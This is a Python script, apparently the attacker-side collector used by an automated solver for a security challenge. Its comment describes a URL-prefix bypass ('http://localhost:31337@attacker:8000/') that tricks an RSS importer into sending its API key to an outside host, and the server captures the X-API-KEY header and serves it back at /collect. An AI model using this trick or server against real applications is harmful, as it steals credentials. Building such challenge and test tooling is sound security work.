#!/usr/bin/env python3
# Collaborator used by the CI solver instead of an external requestbin. The
# target's RSS importer calls the internal API through an adapter that attaches
# the API key to any URL matching the "http://localhost:31337" prefix; a URL
# like http://localhost:31337@attacker:8000/ still matches the prefix but
# resolves to this host, so we receive the request (and its X-API-KEY header).
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
captured = []


class H(BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        key = self.headers.get("X-API-KEY")
        if self.path == "/collect":
            body = (captured[-1] if captured else "").encode()
        else:
            if key:
                captured.append(key)
            body = b"<rss><channel></channel></rss>"
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
